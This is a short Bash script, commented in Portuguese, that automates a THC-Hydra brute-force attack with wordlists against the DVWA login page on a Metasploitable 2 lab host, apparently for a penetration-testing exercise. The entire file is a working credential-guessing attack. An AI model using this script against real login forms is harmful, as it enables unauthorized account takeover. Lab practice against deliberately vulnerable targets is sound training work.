#!/bin/bash
# Script de automação do ataque de força bruta contra formulário de Login Web (DVWA) utilizando THC-Hydra
# Alvo: Metasploitable 2 - DVWA (192.168.56.101)

ALVO="192.168.56.101"
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/senhas.txt"
ENDPOINT="/dvwa/login.php"
FORM_DATA="username=^USER^&password=^PASS^&Login=Login"
FAIL_CONDITION="Login failed"

echo "[*] Iniciando ataque de forca bruta web no DVWA ($ALVO)..."
hydra -V -L "$USERS" -P "$PASSWORDS" "$ALVO" http-post-form "$ENDPOINT:$FORM_DATA:$FAIL_CONDITION"
